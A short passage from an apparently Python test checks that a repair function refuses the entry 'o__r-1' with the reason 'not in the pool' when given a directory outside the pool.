    missing = repair.apply(stage, [tmp_path / "elsewhere"], jobs / "oracle", jobs / "nop", None)
    assert (missing["o__r-1"]["decision"], missing["o__r-1"]["reason"]) == ("refused", "not in the pool")
